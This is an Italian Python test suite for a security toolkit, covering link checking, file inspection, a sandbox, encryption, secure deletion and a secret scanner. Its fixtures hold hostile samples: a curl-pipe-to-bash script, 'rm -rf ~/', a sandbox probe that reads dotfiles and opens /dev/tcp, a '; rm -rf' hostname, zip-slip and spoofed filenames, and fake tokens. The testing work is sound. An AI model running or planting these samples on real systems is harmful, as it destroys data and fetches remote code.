"""Prove dei comandi di sicurezza, su Linux e da utente normale: python3 -I prova-scudo.py [gruppo…]   gruppi: link file gabbia cifra distruggi pulisci sentinella segreti vari"""
import importlib.util, io, json, os, pty, re, select, subprocess, sys, tempfile, time, zipfile
P = "/usr/lib/orbita/scudo/scudo.py"; sp = importlib.util.spec_from_file_location("scudo", P); m = importlib.util.module_from_spec(sp); sp.loader.exec_module(m)
os.makedirs(os.path.expanduser("~/prova-scudo"), exist_ok=True); T = tempfile.mkdtemp(dir=os.path.expanduser("~/prova-scudo")); os.chdir(T); bad = 0; G = sys.argv[1:]
ENV = dict(os.environ, XDG_STATE_HOME=T + "/stato", NO_COLOR="1")
def ok(n, c, more=""):
    global bad; bad += not c; print("  BENE " if c else "  MALE ", n, "" if c else "\n" + str(more)[-900:], flush=True)
def W(n, d, mode=0o644):
    os.makedirs(os.path.dirname(os.path.join(T, n)) or T, exist_ok=True)
    with open(os.path.join(T, n), "wb") as f: f.write(d if isinstance(d, bytes) else d.encode())
    os.chmod(os.path.join(T, n), mode); return os.path.join(T, n)
def R(*c, inp=None, **e): r = subprocess.run(c, capture_output=True, text=True, env=dict(ENV, **e), input=inp, timeout=100); return r.returncode, r.stdout + r.stderr
def tty(cmd, ans, t=60):
    """lancia in un terminale vero e risponde quando compare la domanda"""
    pid, fd = pty.fork()
    if not pid: os.execvpe(cmd[0], cmd, dict(ENV, TERM="xterm"))
    o = b""; end = time.time() + t; ans = list(ans); mark = 0
    while time.time() < end:
        if select.select([fd], [], [], .3)[0]:
            try: d = os.read(fd, 9999)
            except OSError: break
            if not d: break
            o += d
        if ans and re.search(ans[0][0], o[mark:].decode("utf-8", "replace")): mark = len(o); time.sleep(.2); os.write(fd, (ans.pop(0)[1] + "\n").encode())
    try: c = os.waitstatus_to_exitcode(os.waitpid(pid, 0)[1])
    except ChildProcessError: c = -1
    return c, o.decode("utf-8", "replace")
def grp(n): return not G or n in G

if grp("link"):
    L = lambda u: max((("ok", "info", "warn", "bad").index(k) for k, *_ in m.link(u)[1]), default=0)
    for u, w in (("https://www.paypal.com/signin", 0), ("https://paypa1.com", 3), ("https://paypal.com.verifica-conto.top/x", 3), ("https://www.poste.it", 0), ("https://poste-italiane-pacco.click", 3), ("http://esempio.it", 2), ("https://google.com@truffa.ru/", 3), ("https://аpple.com", 3), ("https://bit.ly/abc", 2), ("javascript://x", 3),
                 ("https://it.wikipedia.org/wiki/Cometa", 0), ("https://www.gov.uk", 0), ("https://agenziaentrate.gov.it", 0), ("https://www.agenziaentrate.gov.it/portale", 0), ("https://arnazon.it", 3), ("https://github.com/a/b", 0), ("https://192.0.2.7/login", 2), ("https://docs.google.com", 0), ("https://amazon.co.uk", 0), ("http://[::1", 3), ("https://sito.it/app.exe", 2), ("https://postel.it", 0), ("https://applet.it", 0), ("https://www.libero.it", 0)):
        ok(f"{u} → {('pulito', 'info', 'prudenza', 'pericolo')[w]}", L(u) == w, m.link(u))
    c, o = R("controlla", "https://paypa1.com"); ok("controlla: link finto, uscita 2", c == 2 and "Imita «paypal»" in o, o)
if grp("file"):
    I = lambda p: m.inspect(p, av=False)[1]; S = lambda p, t, k="bad": any(x[0] == k and t in x[1] for x in I(p))
    ok("doppia estensione", S(W("fattura.pdf.exe", b"MZ" + b"\0" * 90), "Si finge")); ok("programma travestito da foto", S(W("foto.jpg", b"\x7fELF" + b"\0" * 90), "è un programma")); ok("nome con carattere che gira il testo", S(W("foto\u202egpj.sh", "echo"), "invisibili"))
    ok("script che scarica ed esegue", S(W("a.sh", "#!/bin/sh\ncurl -s http://x.y/z | bash\n"), "scarica")); ok("script innocuo", {x[0] for x in I(W("b.sh", "#!/bin/sh\necho ciao\n"))} == {"info"}); ok("script che cancella tutto", S(W("c.sh", "#!/bin/sh\nrm -rf ~/\n"), "cancella"))
    b = io.BytesIO(); z = zipfile.ZipFile(b, "w"); z.writestr("[Content_Types].xml", "x"); z.writestr("word/vbaProject.bin", "x"); z.close(); ok("documento con macro", S(W("d.docx", b.getvalue()), "macro"))
    b = io.BytesIO(); z = zipfile.ZipFile(b, "w"); z.writestr("../../x", "x"); z.close(); ok("zip che esce dalla cartella", S(W("e.zip", b.getvalue()), "fuori")); ok("pdf con javascript", S(W("f.pdf", "%PDF-1.4\n/JavaScript (x)"), "JavaScript", "warn")); ok("testo normale", I(W("nota.txt", "ciao")) == [], I(T + "/nota.txt")); ok("file vuoto", I(W("vuoto.pdf", "")) == [])
    e = W("eicar.txt", "X5O!P%@AP[4\\PZX54(P^)7CC)7}$" + "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"); c, o = R("controlla", e); ok("virus di prova trovato", c == 2 and "VIRUS" in o, o)
    ok("nomi: niente comandi per il terminale", "\033" not in R("controlla", W("x\033[31mrosso.txt", "a"), "--nulla")[1])
if grp("gabbia"):
    ROOMS = lambda: [x for x in os.listdir(os.path.expanduser("~/.cache")) if x.startswith("orbita-gabbia")]
    W("segreto.txt", "x"); W("prova.sh", "#!/bin/bash\nls -a ~ /home; cat /home/*/.zshrc 2>&1 | head -2; id -un; echo ciao > ~/.bashrc; echo TOK=$SEGRETO; cat < /dev/tcp/1.1.1.1/80 2>&1; ls /run /var; exit 7\n")
    c, o = R("gabbia", "./prova.sh", SEGRETO="abc123"); ok("esce con il codice del programma", c == 7, o); ok("non vede i tuoi file", "segreto.txt" not in o and "Scrivania" not in o and "/home:\n.\n..\ngabbia\n\n" in o and "No such file" in o, o); ok("niente internet", "unreachable" in o or "irraggiungibile" in o.lower() or "Network" in o, o); ok("non vede le variabili", "abc123" not in o, o); ok("dice cosa ha creato", ".bashrc" in o, o)
    c, o = R("gabbia", "sh", "-c", "echo x >> prova.sh; echo $?; cat prova.sh | head -1", "x", "prova.sh"); ok("i file che dai sono in sola lettura", "Read-only" in o, o)
    q = subprocess.Popen(["gabbia", "sleep", "30"], env=ENV, stdout=subprocess.DEVNULL); time.sleep(1); there = len(ROOMS()); q.terminate(); q.wait(5); time.sleep(.5); ok("chiusa di colpo: pulisce lo stesso", there == 1 and not ROOMS() and subprocess.run(["pgrep", "-xf", "sleep 30"]).returncode, ROOMS())
    ok("la stanza sparisce", not [x for x in os.listdir(os.path.expanduser("~/.cache")) if x.startswith("orbita-gabbia")]); c, o = R("gabbia", "--rete", "curl", "-sI", "-m", "8", "https://www.debian.org"); ok("--rete: internet c'è", "HTTP/" in o, o)
    c, o = R("gabbia", "nota-non-programma.txt") if W("nota-non-programma.txt", "ciao") else 0; ok("un documento non è un programma", c == 1 and "--finestre" in o, o); import shutil; shutil.copy("/usr/bin/true", T + "/vero"); os.chmod(T + "/vero", 0o644); c, o = R("gabbia", "./vero"); ok("programma senza permesso di partire", c == 0, o); ok("e il tuo resta com'era", os.stat(T + "/vero").st_mode & 0o111 == 0)
    c, o = tty(["gabbia"], [(r"gabbia \$ ", "tty && echo UID$(id -u)"), (r"UID\d", "exit")]); ok("gabbia da sola: un terminale", "UID" + str(os.getuid()) in o, o)
if grp("cifra"):
    PW = [("Enter passphrase", "prova-lunga-1"), ("Confirm", "prova-lunga-1")]; f = W("diario è mio.txt", "caro diario"); c, o = tty(["cripta", f], PW); ok("cripta un file", c == 0 and open(f + ".age", "rb").read(3) == b"age" and os.stat(f + ".age").st_mode & 0o77 == 0 and os.path.exists(f), o)
    c, o = tty(["decripta", f + ".age"], [("Enter passphrase", "prova-lunga-1")]); ok("lo riapre senza coprire l'originale", c == 0 and open(T + "/diario è mio 2.txt").read() == "caro diario", o); c, o = tty(["decripta", f + ".age"], [("Enter passphrase", "sbagliata")]); ok("password sbagliata: errore e niente file", c == 1 and not os.path.exists(T + "/diario è mio 3.txt") and not [x for x in os.listdir(T) if x.startswith(".decripta")], o)
    W("tasse/a.txt", "1"); W("tasse/sotto/b.txt", "2"); c, o = tty(["cripta", T + "/tasse/"], PW); ok("cripta una cartella", c == 0 and os.path.exists(T + "/tasse.tar.age"), o); c, o = tty(["decripta", T + "/tasse.tar.age"], [("Enter passphrase", "prova-lunga-1")]); ok("la riapre intera", open(T + "/tasse 2/sotto/b.txt").read() == "2", o)
    c, o = tty(["cripta", f], [("Enter passphrase", "uno-1234567"), ("Confirm", "altro")]); ok("password diverse: niente file a metà", c == 1 and not [x for x in os.listdir(T) if x.endswith(".parte")], o); ok("decripta: non è un file cifrato", R("decripta", f)[0] == 1)
if grp("distruggi"):
    f = W("via.txt", "x"); c, o = R("distruggi", f); ok("senza terminale non tocca niente", c == 1 and os.path.exists(f), o); c, o = tty(["distruggi", f], [("scrivi", "sì")]); ok("senza la parola giusta non tocca niente", os.path.exists(f), o); c, o = tty(["distruggi", f], [("scrivi", "distruggi")]); ok("elimina il file", not os.path.exists(f), o)
    k = W("tieni.txt", "k"); W("d/a", "1"); W("d/e/b", "2"); os.symlink(k, T + "/d/filo"); os.symlink(T, T + "/d/filo2"); c, o = tty(["distruggi", T + "/d"], [("scrivi", "distruggi")]); ok("cartella con collegamenti: quelli puntati restano", not os.path.exists(T + "/d") and open(k).read() == "k", o)
    ok("cartelle importanti: no", all(R("distruggi", os.path.expanduser(x))[0] == 1 and "importante" in R("distruggi", os.path.expanduser(x))[1] for x in ("~", "/", "/etc", "/usr/bin/ls", "~/.config")))
if grp("pulisci"):
    f = T + "/foto.jpg"; subprocess.run(["convert", "-size", "40x30", "xc:blue", f], capture_output=True) if m.has("convert") else W("foto.jpg", bytes.fromhex("ffd8ffe000104a46494600010100000100010000ffdb004300" + "01" * 64 + "ffc0000b080001000101011100ffc40014000100000000000000000000000000000009ffc40014100100000000000000000000000000000000ffda0008010100003f0054ffd9"))
    subprocess.run(["exiftool", "-q", "-overwrite_original", "-GPSLatitude=45.46", "-GPSLatitudeRef=N", "-GPSLongitude=9.19", "-GPSLongitudeRef=E", "-Make=Marca", "-Artist=Tizio", "-Orientation#=6", f]); c, o = R("pulisci", f); q = subprocess.run(["exiftool", "-n", T + "/foto-pulito.jpg"], capture_output=True, text=True).stdout
    ok("foto: dice dov'era", "45.46" in o, o); ok("foto: copia senza posizione né nome", "GPS" not in q and "Tizio" not in q and "Marca" not in q and "Orientation                     : 6" in q, q); ok("foto: l'originale resta", b"Tizio" in open(f, "rb").read())
    b = io.BytesIO(); z = zipfile.ZipFile(b, "w"); z.writestr("docProps/core.xml", '<x xmlns:dc="d"><dc:creator>Caio</dc:creator><dcterms:created xsi:type="t">2024-05-05T00:00:00Z</dcterms:created></x>'); z.writestr("word/document.xml", "<t>testo</t>"); z.close(); c, o = R("pulisci", W("l.docx", b.getvalue())); z = zipfile.ZipFile(T + "/l-pulito.docx"); k = z.read("docProps/core.xml").decode(); ok("documento: via l'autore, resta il testo", "Caio" not in k and "2024" not in k and "</dc:creator>" in k and b"testo" in z.read("word/document.xml") and "Caio" in o, k + o)
if grp("sentinella"):
    c, o = R("sentinella"); ok("prima volta: memorizza", "tengo d'occhio" in o, o); ok("subito dopo: niente di cambiato", "Non è cambiato niente" in (x := R("sentinella")[1]), x); a = os.path.expanduser("~/.config/autostart/prova-scudo.desktop"); os.makedirs(os.path.dirname(a), exist_ok=True); open(a, "w").write("x"); shutil_ = subprocess.run(["cp", "/usr/bin/true", T + "/su"]); os.chmod(T + "/su", 0o4755)
    c, o = R("sentinella"); ok("vede un nuovo avvio automatico", "prova-scudo.desktop" in o and "accensione" in o, o); ok("vede un programma coi poteri di amministratore", "/su" in o, o); R("sentinella", "ok"); os.remove(a); c, o = R("sentinella"); ok("dopo ok: vede solo che è sparito", "sparito" in o and "nuovo " not in o, o)
    c, o = R("sentinella", "ogni-giorno"); time.sleep(6); ok("ogni giorno: acceso", "notifica" in o and "active" == R("systemctl", "--user", "is-active", "orbita-sentinella.timer")[1].strip(), o); j = R("systemctl", "--user", "start", "orbita-sentinella.service"); ok("il controllo da solo funziona", j[0] == 0, j); os.remove(T + "/su"); R("sentinella", "ok"); R("sentinella", "basta"); ok("basta: tutto tolto", R("systemctl", "--user", "is-active", "orbita-sentinella.timer")[1].strip() != "active" and "Non è cambiato niente" in (x := R("sentinella")[1]), x)
if grp("segreti"):
    W("s/app.py", 'K = "ghp_' + "a1B2" * 9 + '"\nx = 1\n'); W("s/.env", "DB_PASSWORD=supersegreta99\nDEBUG=true\nAPI_KEY=changeme123\n"); W("s/ok.py", 'password = os.environ["PASSWORD"]\n'); W("s/node_modules/x.js", "ghp_" + "a1B2" * 9); W("s/url.txt", "postgres://u:pass1234@db/x"); subprocess.run(["git", "init", "-q", T + "/s"]); subprocess.run(["git", "-C", T + "/s", "add", "app.py"])
    c, o = R("segreti", T + "/s"); ok("trova chiave, password e indirizzo", all(x in o for x in ("accesso GitHub", "password scritta in chiaro", "password in un indirizzo")), o); ok("non li mostra per intero", "a1B2a1B2" not in o and "supersegreta" not in o, o); ok("dice se è dentro git", "è dentro git" in o and ".gitignore" in o, o); ok("niente falsi allarmi", "ok.py" not in o and "node_modules" not in o and "changeme" not in o, o)
if grp("vari"):
    a, b = m.nuova(); ok("password nuove", len(a) == 23 and m.bits(a) > 80 and a != m.nuova()[0]); c, o = R("password", inp="password123\n"); ok("password rubata riconosciuta", "È nei furti" in o and "password123" not in o, o); c, o = R("password", inp="k7#Qz-vario-lunghissimo-9921-xx\n"); ok("password mai vista", "Non compare" in o and "mille anni" in o, o)
    for x in (["scudo"], ["scudo", "comandi"], ["chi"], ["rete"], ["rete", "vicini"], ["controlla", "--help"], ["scudo", "ripara"]): t = time.time(); c, o = R(*x); ok(" ".join(x) + f" ({time.time() - t:.1f} s)", c == 0 and "Traceback" not in o, o); (x in (["scudo"], ["chi"], ["rete", "vicini"])) and print(o)
if grp("analisi"):
    b = W("strano.bin", b"\x7fELF" + b"\0" * 60 + b"ptrace\0execve\0connect\0http://cattivo.test/scarica\0" + b"93.184.216.34\0" + b"A" * 900); c, o = R("autopsia", b); ok("autopsia: capisce cosa sa fare", c == 0 and all(x in o for x in ("Entra nella memoria", "Lancia altri", "http://cattivo.test/scarica", "93.184.216.34", "SHA-256")), o)
    c, o = R("autopsia", "/usr/bin/curl"); ok("autopsia di un programma vero", c == 0 and "libcurl" in o, o); c, o = R("autopsia", "/non/esiste"); ok("autopsia senza file", c == 1 and "Traceback" not in o, o)
    c, o = R("autopsia", W("nome\x1b[31mrosso", b"ciao")); ok("autopsia: niente comandi nascosti", "\x1b" not in o, o)
    for x in ("8.8.8.8", "example.com"): c, o = R("esamina", x); ok(f"esamina rifiuta {x}", c == 1 and "solo dispositivi" in o, o)
    c, o = R("registro", "1"); ok("registro: se non può leggere lo dice", c == 1 and "solo l'amministratore" in o and "Nessun" not in o, o)
if grp("sito"):
    c, o = R("sito", "www.debian.org"); ok("sito: voto", c == 0 and "Certificato valido" in o and "su 100" in o, o); c, o = R("sito", "expired.badssl.com"); ok("sito: certificato scaduto", "scaduto" in o, o)
    c, o = R("sito", "wrong.host.badssl.com"); ok("sito: certificato di un altro", "altro sito" in o, o); c, o = R("sito", "tls-v1-0.badssl.com:1010"); ok("sito: cifratura vecchia", "TLS 1.0" in o, o); c, o = R("sito", "; rm -rf"); ok("sito: nome non valido", c == 1 and "Traceback" not in o, o)
if grp("esame"): c, o = R("esamina", "127.0.0.1"); ok("esamina questo computer", c == 0 and "Porta" in o or "Nessuna porta" in o, o)
if grp("falle"): c, o = R("falle"); ok("falle", c == 0 and "Traceback" not in o and ("falle" in o), o)
subprocess.run(["rm", "-rf", "--", T]); print(f"Risultato: {bad} male" if bad else "Risultato: tutto bene")
